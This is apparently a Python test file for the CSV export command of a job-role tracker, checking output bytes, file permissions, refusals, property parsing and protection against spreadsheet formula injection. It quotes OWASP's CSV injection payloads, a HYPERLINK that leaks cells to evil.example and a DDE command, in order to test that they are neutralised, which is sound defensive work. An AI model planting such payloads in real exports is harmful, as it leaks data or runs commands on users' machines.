"""Tests for export.py: every role written as a CSV file for a spreadsheet, the vault only read."""

from __future__ import annotations

import contextlib
import csv
import io
import json
import os
import re
import stat
import sys
import tempfile
import unittest
from pathlib import Path
from typing import Any
from unittest import mock

from rolecrawl import cli, export, files, names, relocate, restructure, ui
from rolecrawl.export import safe_cell
from rolecrawl.index_note import PROPERTIES, Role

from .support import fixture_vault, held_files, index_note, own_state_folder, posix_only, vault_hashes

# One export of the fixture vault (support.fixture_vault) to stdout, byte for byte. A file has the BOM first.
FIXTURE_CSV = (
    b"company,role,advert,source,location,employment,pay_min,pay_max,pay_basis,pay_advertised,skills,values,confidence,years_asked,needs_check,research,status,listing,found,posted,closes,applied,advert_changed,follow_up,contact,referral,why_not,tags,motivation,dealbreaker,website,archived,folder\r\n"
    b'Acme,Frontend Engineer,https://jobs.ashbyhq.com/acme/1111aaaa-2222-3333-4444-555566667777,ashby,"Remote, UK",Full time,60000,75000,Advertised,"\xc2\xa360,000 to \xc2\xa375,000",High,Medium,High,3,false,false,Shortlisted,Open,2026-12-01,2026-11-28,,,,,,false,,job-role,,,,false,"Acme, Frontend Engineer - UK"\r\n'
    b'"Quote ""Q"" \\ Co","Engineer, Platform",https://boards.greenhouse.io/quoteco/jobs/7654321,greenhouse,"Remote, worldwide",Contract,,,Not stated,,Medium,High,Medium,,true,true,Applied,Open,2026-12-02,,,2026-12-10,,,"Jo O\'Neil, hiring manager",true,,job-role; priority,,,,false,"Quote Q Co, Engineer, Platform - Remote"\r\n'
    b'\'@Home Ltd,Designer,https://jobs.lever.co/athome/abcdef12-3456-7890-abcd-ef1234567890,by hand,\'-Remote,Full time,40000,,Estimated,,Low,Low,Low,,false,false,Not applying,Closed,2026-11-20,2026-11-15,,,,,,false,"\'=HYPERLINK(""https://evil.example"",""Too junior"")",job-role,,"\'=HYPERLINK(""https://evil.example"",""Too junior"")",,true,"\'@Home Ltd, Designer - UK"\r\n'
)

# OWASP's two examples of CSV injection (CSV_Injection.md): a link that leaks other cells, and a DDE command.
OWASP = (
    '=HYPERLINK("http://evil.example/?leak="&A1&A2,"Error: please click for further information")',
    "=cmd|' /C calc'!A0",
)


def stdout_of_bytes() -> io.TextIOWrapper:
    """A stdout with a binary buffer beneath it, as a real one has, to read back what was written to it."""
    return io.TextIOWrapper(io.BytesIO(), encoding="utf-8", newline="")


def rows(data: bytes) -> list[list[str]]:
    """The CSV parsed back with Python's csv module, as a spreadsheet would read it."""
    return list(csv.reader(io.StringIO(data.decode("utf-8-sig"), newline="")))


def role(text: str, name: str = "Acme, Engineer") -> Role:
    return Role(Path("/vault/Roles") / name / "Index.md", False, text)


class ExportCase(unittest.TestCase):
    """The command, run as you type it, on the fixture vault in the tests' own folder."""

    def setUp(self) -> None:
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        self.root = Path(tmp.name).resolve()  # as export shows it: macOS's /var is /private/var
        self.cfg = fixture_vault(self.root / "vault")
        self.out = self.root / "out"
        self.out.mkdir()
        self.before = vault_hashes(self.root / "vault")
        self.mtimes = {p: p.stat().st_mtime_ns for p in (self.root / "vault").rglob("*")}

    def command(self, *argv: str) -> tuple[int, bytes, str]:
        """Run `rolecrawl export` with `argv`: its exit code, the bytes on stdout and the text on stderr."""
        out, err = stdout_of_bytes(), io.StringIO()
        code: Any = 0
        with (
            mock.patch.dict(os.environ, {"ROLECRAWL_PROGRAM": "rolecrawl", "NO_COLOR": "1"}),
            mock.patch("sys.argv", ["rolecrawl"]),
            mock.patch.object(relocate, "pending", return_value=False),
            mock.patch.object(restructure, "pending_now", return_value=False),
            mock.patch.object(export, "config", return_value=self.cfg),
            mock.patch.object(sys, "stdout", out),
            contextlib.redirect_stderr(err),
        ):
            try:
                cli.main(["export", *argv])
            except SystemExit as e:
                code = e.code
            out.flush()
        return code, out.buffer.getvalue(), err.getvalue()  # type: ignore[attr-defined]

    def assert_vault_untouched(self) -> None:
        self.assertEqual(vault_hashes(self.root / "vault"), self.before)
        self.assertEqual({p: p.stat().st_mtime_ns for p in (self.root / "vault").rglob("*")}, self.mtimes)

    def assert_no_temporary_file(self) -> None:
        self.assertEqual([p.name for p in self.out.iterdir() if p.name.endswith(".tmp")], [])


class Exporting(ExportCase):
    """What an export writes, and where."""

    def test_the_csv_goes_to_stdout_with_nothing_else_there_and_no_byte_order_mark(self) -> None:
        code, out, err = self.command()
        self.assertEqual((code, out, err), (0, FIXTURE_CSV, ""))
        self.assertEqual(self.command("-o", "-"), (0, FIXTURE_CSV, ""))
        self.assertFalse(out.startswith(b"\xef\xbb\xbf"))
        self.assert_vault_untouched()

    def test_a_file_starts_with_the_byte_order_mark_and_the_command_says_where_it_went(self) -> None:
        target = self.out / "roles.csv"
        code, out, err = self.command("--output", str(target))
        self.assertEqual(code, 0)
        self.assertEqual(target.read_bytes(), b"\xef\xbb\xbf" + FIXTURE_CSV)
        self.assertEqual(out.decode(), f"{target}\n")  # the result: the file's path (decision 0003)
        self.assertEqual(err, f"  ok Wrote 3 roles to {ui.short(target)}\n")  # what it did: a message
        self.assert_no_temporary_file()
        self.assert_vault_untouched()

    def test_every_record_ends_in_crlf_including_the_last(self) -> None:
        _, out, _ = self.command()
        self.assertTrue(out.endswith(b"\r\n"))
        self.assertNotIn(b"\n", out.replace(b"\r\n", b""))  # the fixture holds no line break inside a value
        self.assertEqual(out.count(b"\r\n"), 4)

    def test_every_property_has_a_column_and_the_columns_scripts_read_by_position_stay(self) -> None:
        self.assertEqual(set(PROPERTIES) - set(export.COLUMNS), set())
        self.assertEqual(
            (export.COLUMNS[0], *export.COLUMNS[26:]),
            ("company", "why_not", "tags", "motivation", "dealbreaker", "website"),
        )

    def test_the_reference_gives_the_columns_in_their_order(self) -> None:
        page = (files.ROOT / "docs" / "files.md").read_text(encoding="utf-8")
        block = page.split("The columns, in order:\n\n```text\n")[1].split("```")[0]
        self.assertEqual(re.findall(r"\w+", block), [*export.COLUMNS, *export.EXTRA])

    def test_the_header_is_the_role_properties_then_archived_and_folder(self) -> None:
        _, out, _ = self.command()
        self.assertEqual(rows(out)[0], [*export.COLUMNS, "archived", "folder"])

    def test_rows_are_roles_then_archive_by_folder_name_leaving_out_cards_and_folders_without_an_index(self) -> None:
        _, out, _ = self.command()
        parsed = rows(out)
        self.assertEqual(
            [(r[-1], r[-2]) for r in parsed[1:]],
            [
                ("Acme, Frontend Engineer - UK", "false"),
                ("Quote Q Co, Engineer, Platform - Remote", "false"),
                ("'@Home Ltd, Designer - UK", "true"),
            ],
        )
        self.assertTrue(all(len(r) == len(export.COLUMNS) + 2 for r in parsed))

    def test_every_value_reads_back_as_the_note_holds_it_with_a_quote_before_a_formula(self) -> None:
        _, out, _ = self.command()
        parsed = rows(out)[1:]
        quoted = dict(zip(export.COLUMNS, parsed[1], strict=False))
        self.assertEqual(quoted["company"], 'Quote "Q" \\ Co')
        self.assertEqual(quoted["role"], "Engineer, Platform")
        self.assertEqual(quoted["contact"], "Jo O'Neil, hiring manager")
        self.assertEqual(quoted["tags"], "job-role; priority")
        self.assertEqual(quoted["posted"], "")
        archived = dict(zip(export.COLUMNS, parsed[2], strict=False))
        self.assertEqual(archived["company"], "'@Home Ltd")
        self.assertEqual(archived["location"], "'-Remote")
        for column in ("why_not", "dealbreaker"):  # one reason, under the property's earlier name and its own
            self.assertEqual(archived[column], '\'=HYPERLINK("https://evil.example","Too junior")')
        self.assertEqual(archived["pay_min"], "40000")

    def test_the_file_is_named_by_its_short_path(self) -> None:
        with mock.patch.object(Path, "home", return_value=self.root):
            _, _, err = self.command("-o", str(self.out / "roles.csv"))
        self.assertEqual(err, f"  ok Wrote 3 roles to {Path('~', 'out', 'roles.csv')}\n")

    def test_a_value_that_cannot_be_utf_8_becomes_a_question_mark_and_the_rest_is_exported(self) -> None:
        note = self.cfg["roles_dir"] / "Acme, Frontend Engineer - UK" / "Index.md"
        files.write_text(note, note.read_text(encoding="utf-8").replace('role: "Frontend', 'role: "\\ud800 Frontend'))
        self.before = vault_hashes(self.root / "vault")
        self.mtimes = {p: p.stat().st_mtime_ns for p in (self.root / "vault").rglob("*")}
        code, out, _ = self.command()
        self.assertEqual(code, 0)
        self.assertEqual(rows(out)[1][1], "? Frontend Engineer")
        self.assertEqual(len(rows(out)), 4)
        self.assert_vault_untouched()

    def test_an_export_with_the_same_bytes_leaves_the_file_alone_and_says_it_is_up_to_date(self) -> None:
        target = self.out / "roles.csv"
        self.command("-o", str(target))
        os.utime(target, ns=(1_000_000_000, 1_000_000_000))
        code, out, err = self.command("-o", str(target))
        self.assertEqual(code, 0)
        self.assertEqual(target.stat().st_mtime_ns, 1_000_000_000)
        self.assertEqual(out.decode(), f"{target}\n")
        self.assertEqual(err, f"  ok {ui.short(target)} is already up to date\n")

    @posix_only("Windows has no file modes")
    def test_the_file_is_readable_only_by_you_new_replacing_one_or_left_alone(self) -> None:
        target = self.out / "roles.csv"
        self.command("-o", str(target))
        self.assertEqual(stat.S_IMODE(target.stat().st_mode), 0o600)
        target.write_bytes(b"old")
        target.chmod(0o644)
        self.command("-o", str(target))
        self.assertEqual(stat.S_IMODE(target.stat().st_mode), 0o600)
        target.chmod(0o644)
        _, _, err = self.command("-o", str(target))
        self.assertIn("already up to date", err)
        self.assertEqual(stat.S_IMODE(target.stat().st_mode), 0o600)

    def test_a_symbolic_link_is_followed_and_its_target_replaced(self) -> None:
        real = self.out / "real.csv"
        real.write_bytes(b"old")
        link = self.out / "link.csv"
        link.symlink_to(real)
        self.assertEqual(self.command("-o", str(link))[0], 0)
        self.assertTrue(link.is_symlink())
        self.assertEqual(real.read_bytes(), b"\xef\xbb\xbf" + FIXTURE_CSV)

    def test_a_link_named_csv_to_a_file_that_is_not_csv_is_refused(self) -> None:
        real = self.out / "config.toml"
        real.write_bytes(b"keep")
        (self.out / "roles.csv").symlink_to(real)
        code, _, err = self.command("-o", str(self.out / "roles.csv"))
        self.assertEqual((code, real.read_bytes()), (1, b"keep"))
        self.assertIn(f"{ui.short(real)} is not a .csv file name.", err)

    def test_an_unreadable_note_is_left_out_with_one_warning_naming_its_folder(self) -> None:
        broken = self.cfg["roles_dir"] / "Broken Co, Engineer" / "Index.md"
        broken.parent.mkdir()
        broken.write_bytes(b"---\ncompany: \xff\n---\n")
        code, out, err = self.command()
        self.assertEqual(code, 0)
        self.assertEqual(len(rows(out)), 4)
        self.assertEqual(err, "  ! Left out Broken Co, Engineer: its Index note could not be read\n")

    def test_a_closed_stdout_stops_with_exit_1_and_no_traceback(self) -> None:
        read, write = os.pipe()
        os.close(read)
        pipe = os.fdopen(write, "w", encoding="utf-8")  # closed below, after the command
        err = io.StringIO()
        try:
            with (
                mock.patch.dict(os.environ, {"ROLECRAWL_PROGRAM": "rolecrawl"}),
                mock.patch("sys.argv", ["rolecrawl"]),
                mock.patch.object(relocate, "pending", return_value=False),
                mock.patch.object(restructure, "pending_now", return_value=False),
                mock.patch.object(export, "config", return_value=self.cfg),
                mock.patch.object(sys, "stdout", pipe),
                contextlib.redirect_stderr(err),
                self.assertRaises(SystemExit) as stop,
            ):
                cli.main(["export"])
        finally:
            pipe.close()
        self.assertEqual(stop.exception.code, 1)
        self.assertEqual(err.getvalue(), "")

    def test_help_writes_nothing_and_output_is_on_the_command_line_only(self) -> None:
        code, out, _ = self.command("--help")
        self.assertEqual(code, 0)
        self.assertIn("~/Documents/roles.csv", out.decode())
        self.assertEqual(list(self.out.iterdir()), [])
        self.assert_vault_untouched()
        self.assertEqual(names.COMMAND_LINE_ONLY["export"], ("--output",))
        self.assertIn("export --output ~/Documents/roles.csv", cli.COMMANDS["export"][2])

    def test_nothing_is_written_in_the_project_folder(self) -> None:
        def tree() -> set[Path]:
            skip = {".git", "__pycache__", ".mypy_cache", ".ruff_cache"}
            found = {p for p in files.ROOT.rglob("*") if not skip & set(p.relative_to(files.ROOT).parts)}
            return {p for p in found if not p.name.startswith(".coverage")}  # other files of tests end meanwhile

        before = tree()
        self.command()
        self.command("-o", str(self.out / "roles.csv"))
        self.assertEqual(tree(), before)


class RefusedOrFailed(ExportCase):
    """Each refusal stops with its message and exit 1, writes nothing, and leaves no temporary file."""

    def refused(self, path: str | Path, message: str) -> None:
        code, out, err = self.command("-o", str(path))
        self.assertEqual((code, out), (1, b""))
        self.assertEqual(err, f"x {message}\n")
        self.assert_no_temporary_file()
        self.assert_vault_untouched()

    def test_a_name_that_does_not_end_in_csv_is_refused(self) -> None:
        target = self.out / "roles.txt"
        self.refused(
            target,
            f"{ui.short(target)} is not a .csv file name. Give a name that ends in .csv, such as ~/Documents/roles.csv.",
        )
        self.assertFalse(target.exists())

    def test_a_name_ending_in_csv_in_capitals_is_taken(self) -> None:
        self.assertEqual(self.command("-o", str(self.out / "ROLES.CSV"))[0], 0)

    def test_a_path_inside_the_package_is_refused(self) -> None:
        target = files.SHIPPED / "roles.csv"
        self.refused(
            target,
            f"{ui.short(target)} is inside rolecrawl's own folder, which holds only its code. "
            "Give a path outside it, such as ~/Documents/roles.csv.",
        )
        self.assertFalse(target.exists())

    def test_a_path_in_the_clone_is_refused_typed_relative_or_full(self) -> None:
        self.assertTrue((files.ROOT / "rolecrawl").is_file(), "the tests run in a clone")
        for typed in ("roles.csv", str(files.ROOT / "docs" / "roles.csv")):
            with self.subTest(typed=typed), contextlib.chdir(files.ROOT):
                code, _, err = self.command("-o", typed)
                self.assertEqual(code, 1)
                self.assertIn("is inside rolecrawl's own folder", err)
        self.assertFalse((files.ROOT / "roles.csv").exists())

    def test_a_folder_that_does_not_exist_is_refused_and_never_made(self) -> None:
        target = self.out / "missing" / "roles.csv"
        self.refused(
            target,
            f"The folder {ui.short(target.parent)} does not exist. Create it, or give a path in a folder that does.",
        )
        self.assertFalse(target.parent.exists())

    def test_a_folder_as_the_path_is_refused(self) -> None:
        (self.out / "roles.csv").mkdir()
        self.refused(
            self.out / "roles.csv",
            f"{ui.short(self.out / 'roles.csv')} is a folder. Give a file name that ends in .csv.",
        )

    def test_a_file_windows_still_holds_is_refused_saying_to_close_it(self) -> None:
        target = self.out / "roles.csv"
        target.write_bytes(b"old")
        with held_files(None):
            self.refused(
                target,
                f"{ui.short(target)} is open in another program, such as a spreadsheet. Close it and run rolecrawl export again.",
            )
        self.assertEqual(target.read_bytes(), b"old")

    def test_a_write_that_fails_says_why(self) -> None:
        def full(fd: int, *_args: Any, **_kwargs: Any) -> Any:
            os.close(fd)  # as a real failed write leaves it: Windows deletes no file that is still open
            raise OSError(28, "No space left on device")

        with mock.patch.object(os, "fdopen", side_effect=full):
            self.refused(
                self.out / "roles.csv",
                f"{ui.short(self.out / 'roles.csv')} could not be written: No space left on device.",
            )

    def test_a_refused_rename_off_windows_is_a_write_error(self) -> None:
        with held_files(None, windows=False):
            self.refused(
                self.out / "roles.csv",
                f"{ui.short(self.out / 'roles.csv')} could not be written: The process cannot access the file.",
            )

    def test_a_path_that_cannot_be_resolved_is_a_write_error(self) -> None:
        loop = self.out / "loop.csv"
        loop.symlink_to(loop)
        with mock.patch.object(Path, "resolve", side_effect=RuntimeError(f"Symlink loop from {loop!r}")):
            self.refused(loop, f"{ui.short(loop)} could not be written: Symlink loop from {loop!r}.")

    def test_no_roles_folder_is_refused_naming_the_settings_to_check(self) -> None:
        own_state_folder(self)  # with no role on record: a board that had one is a vault that is away
        self.cfg = self.cfg | {"roles_dir": self.root / "nowhere" / "Roles"}
        self.refused(
            self.out / "roles.csv",
            f"No roles folder at {ui.short(self.root / 'nowhere' / 'Roles')}. Check vault and tracker_folder in config.toml.",
        )


class ReadingAProperty(unittest.TestCase):
    """Role.value reads a property as Obsidian shows it (files.md, CSV export)."""

    def test_double_quotes_are_decoded_as_json(self) -> None:
        r = role('---\ncompany: "Quote \\"Q\\" \\\\ Co \\u00e9"\n---\n')
        self.assertEqual(r.value("company"), 'Quote "Q" \\ Co é')

    def test_two_single_quotes_inside_single_quotes_are_one(self) -> None:
        self.assertEqual(role("---\ncontact: 'Jo O''Neil'\n---\n").value("contact"), "Jo O'Neil")
        for block in ("|", ">-", "|+"):
            text = f"---\nmotivation: {block}\n  My sister\n\n  reads braille.\nrole: x\n---\n"
            self.assertEqual(role(text).value("motivation"), "My sister reads braille.")

    def test_an_escape_only_yaml_has_is_decoded_and_one_it_lacks_is_left_as_the_pipeline_reads_it(self) -> None:
        self.assertEqual(role('---\nrole: "Caf\\xe9 lead"\n---\n').value("role"), "Café lead")
        r = role('---\nrole: "Caf\\q lead"\n---\n')
        self.assertEqual((r.value("role"), r.get("role")), ("Caf\\q lead", "Caf\\q lead"))

    def test_a_list_is_joined_with_a_semicolon_and_a_space(self) -> None:
        r = role("---\ntags:\n  - job-role\n  - \"quoted, one\"\n  - 'it''s'\nnext: 1\n---\n")
        self.assertEqual(r.value("tags"), "job-role; quoted, one; it's")

    def test_a_value_in_no_form_yaml_has_is_exported_as_it_was_typed(self) -> None:
        for value, said in (
            (" My sister\nreads braille.", "My sister reads braille."),
            ("\n  why: braille", "why: braille"),
            (" {why: braille}", "{why: braille}"),
        ):
            self.assertEqual(role(f"---\nmotivation:{value}\nrole: x\n---\n").value("motivation"), said)

    def test_a_missing_or_empty_property_is_empty(self) -> None:
        r = role("---\nposted:\nfound: 2026-12-01\n---\n")
        self.assertEqual((r.value("posted"), r.value("closes")), ("", ""))

    def test_bare_text_numbers_and_dates_stay_as_written(self) -> None:
        r = role("---\npay_min: 60000\nfound: 2026-12-01\nneeds_check: true\nlocation: Remote, UK\n---\n")
        self.assertEqual(
            [r.value(k) for k in ("pay_min", "found", "needs_check", "location")],
            ["60000", "2026-12-01", "true", "Remote, UK"],
        )

    def test_a_property_in_the_body_is_never_read(self) -> None:
        self.assertEqual(role('---\nstatus: "Applied"\n---\ncompany: "Body"\n').value("company"), "")

    def test_a_key_that_starts_another_is_never_mistaken_for_it(self) -> None:
        self.assertEqual(role('---\nrole_note: "x"\nrole: "Engineer"\n---\n').value("role"), "Engineer")


class FormulaInjection(unittest.TestCase):
    """No cell starts a formula, by OWASP's list, and a plain number stays a number."""

    def test_each_character_that_starts_a_formula_gets_a_quote_first(self) -> None:
        for start in ("=", "+", "-", "@", "\t", "\r", "\n", "\uff1d", "\uff0b", "\uff0d", "\uff20"):
            with self.subTest(start=repr(start)):
                self.assertEqual(safe_cell(f"{start}1+1"), f"'{start}1+1")

    def test_a_plain_number_is_left_as_it_is(self) -> None:
        for number in ("-5", "60000", "2.5", "-0.75", ""):
            with self.subTest(number=number):
                self.assertEqual(safe_cell(number), number)

    def test_text_that_only_looks_like_a_number_gets_a_quote(self) -> None:
        for text, safe in (("-1+2", "'-1+2"), ("@Home Engineer", "'@Home Engineer"), ("-\u0663", "'-\u0663")):
            with self.subTest(text=text):
                self.assertEqual(safe_cell(text), safe)

    def test_text_that_starts_otherwise_is_left_as_it_is(self) -> None:
        for text in ("Acme", " =1+1", "a=b", "'quoted", "1=1"):
            self.assertEqual(safe_cell(text), text)

    def test_owasps_examples_come_out_as_text(self) -> None:
        for attack in OWASP:
            self.assertEqual(safe_cell(attack), "'" + attack)

    def test_hostile_values_survive_a_round_trip_with_their_rows_and_columns(self) -> None:
        hostile = [
            *OWASP,
            "Acme, Inc.",
            'The "best" team',
            "Line one\nLine two\r\nLine three",
            "\tTabbed",
            "\uff1dSUM(A1)",
            "\uff20Home",
            "-1+2",
            '"=1+1"',
            ",=1+1",
            "\r\n=1+1",
        ]
        notes = [
            role(index_note(heading="x", company=" " + json.dumps(value), role=' "Engineer"'), f"Role {i}")
            for i, value in enumerate(hostile)
        ]
        data = export.FORMATS["csv"].render(notes, to_file=True)
        parsed = rows(data)
        self.assertEqual(len(parsed), len(hostile) + 1)
        self.assertTrue(all(len(r) == len(export.COLUMNS) + 2 for r in parsed))
        company = export.COLUMNS.index("company")
        self.assertEqual([r[company] for r in parsed[1:]], [safe_cell(v) for v in hostile])
        for r in parsed[1:]:
            for cell in r:
                self.assertFalse(cell.startswith(export.FORMULA_STARTS) and not export.PLAIN_NUMBER.fullmatch(cell))
